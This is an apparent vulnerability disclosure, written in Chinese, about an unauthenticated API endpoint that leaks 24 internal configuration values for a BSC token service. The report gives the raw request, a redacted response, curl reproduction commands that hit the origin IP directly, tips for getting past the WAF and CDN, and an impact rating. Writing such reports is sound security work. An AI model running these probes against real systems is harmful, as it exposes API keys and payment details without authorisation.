# api.<domain> /api/config/system 未认证读取系统配置

## 结论
API vhost 的 `/api/config/system` 被鉴权白名单按路径放行，未认证即 200 JSON，返回 24 项内部配置。

## 请求（原始）
```
GET /api/config/system HTTP/1.1
Host: api.<domain>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
Connection: close
```
（无 Cookie / 无 Authorization / 无 Token）

## 响应（脱敏后结构）
```
HTTP/1.1 200 OK
Content-Type: application/json
len=942

{
  "configs": {
    "rpc_urls_bsc-mainnet": "https://bsc-mainnet.nodereal.io/v1/<REDACTED>",
    "dynamic_tax_penalty_receiver": "0xcCE2702F9C5F359E1C0B1068a6eCE1Df67fB1E66",
    "dynamic_tax_base_bps": "3000",
    "CURRENT_NETWORK": "bsc-mainnet",
    "MEAA_PRICE_USDT": "1",
    "last_scanned_block_bsc-mainnet": "133006702"
    /* 另有 dynamic_tax_* 分级参数等共 24 项 */
  },
  "success": true
}
```

## 基线（用于排除"全站无鉴权"与"WAF 伪造 200"）
```
GET /api/admin/banners            -> HTTP/1.1 401  len=0
GET /api/zzq-nonexist-43185       -> HTTP/1.1 401  len=0
```

## 复现命令
```bash
IP=<origin-ip>
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

curl -sSk --noproxy '*' -A "$UA" --resolve api.<domain>:443:$IP \
  "https://api.<domain>/api/config/system" -o cfgsys.json \
  -w 'main     %{http_code} len=%{size_download} ct=%{content_type}\n'

curl -sSk --noproxy '*' -A "$UA" --resolve api.<domain>:443:$IP \
  "https://api.<domain>/api/admin/banners" -o /dev/null \
  -w 'protected %{http_code} len=%{size_download}\n'

curl -sSk --noproxy '*' -A "$UA" --resolve api.<domain>:443:$IP \
  "https://api.<domain>/api/zzq-nonexist-43185" -o /dev/null \
  -w 'random    %{http_code} len=%{size_download}\n'

# 校验响应确实为 JSON 配置结构
python3 -c "import json;d=json.load(open('cfgsys.json'));print(len(d['configs']),d.get('success'))"
```

## 判据
- main: 200，`application/json`，`{"configs":{...},"success":true}`，configs 字段数 >20 → 成立
- protected / random: 401 且 len=0 → 说明站点鉴权生效，`/api/config/system` 是显式白名单例外
- 三条全 200 → 属全站无鉴权，另行定性；main 为 401 → 路径不在该版本/需凭据，换 `/api/config`、`/api/configs`、`/api/system/config` 或从前端 bundle 重新提取

## 失败常见原因
1. 本地代理改变源 IP → WAF 拦截；用 `--noproxy '*'`
2. 未 `--resolve` 命中 CDN → 返回静态 404/200 干扰判断
3. 空 UA → WAF 403；带正常浏览器 UA
4. 200 但为 HTML 登录页 → 必须校验 JSON + success 字段
5. 只发一条主请求就下结论 → 缺基线会被复核判为不可采信

## 影响
- RPC 供应商 API key 外泄：第三方可盗用配额、产生计费、污染或耗尽服务
- 罚金接收钱包 + 动态税率分级参数外泄：便于资金流分析、定向钓鱼、税率机制逆向
- 当前网络/代币价格/最后扫描区块高度：暴露内部调度与结算节奏，可用于推断扫描与出块处理周期
- 定级 medium；若 key 具备写权限或可盗刷付费额度则上调
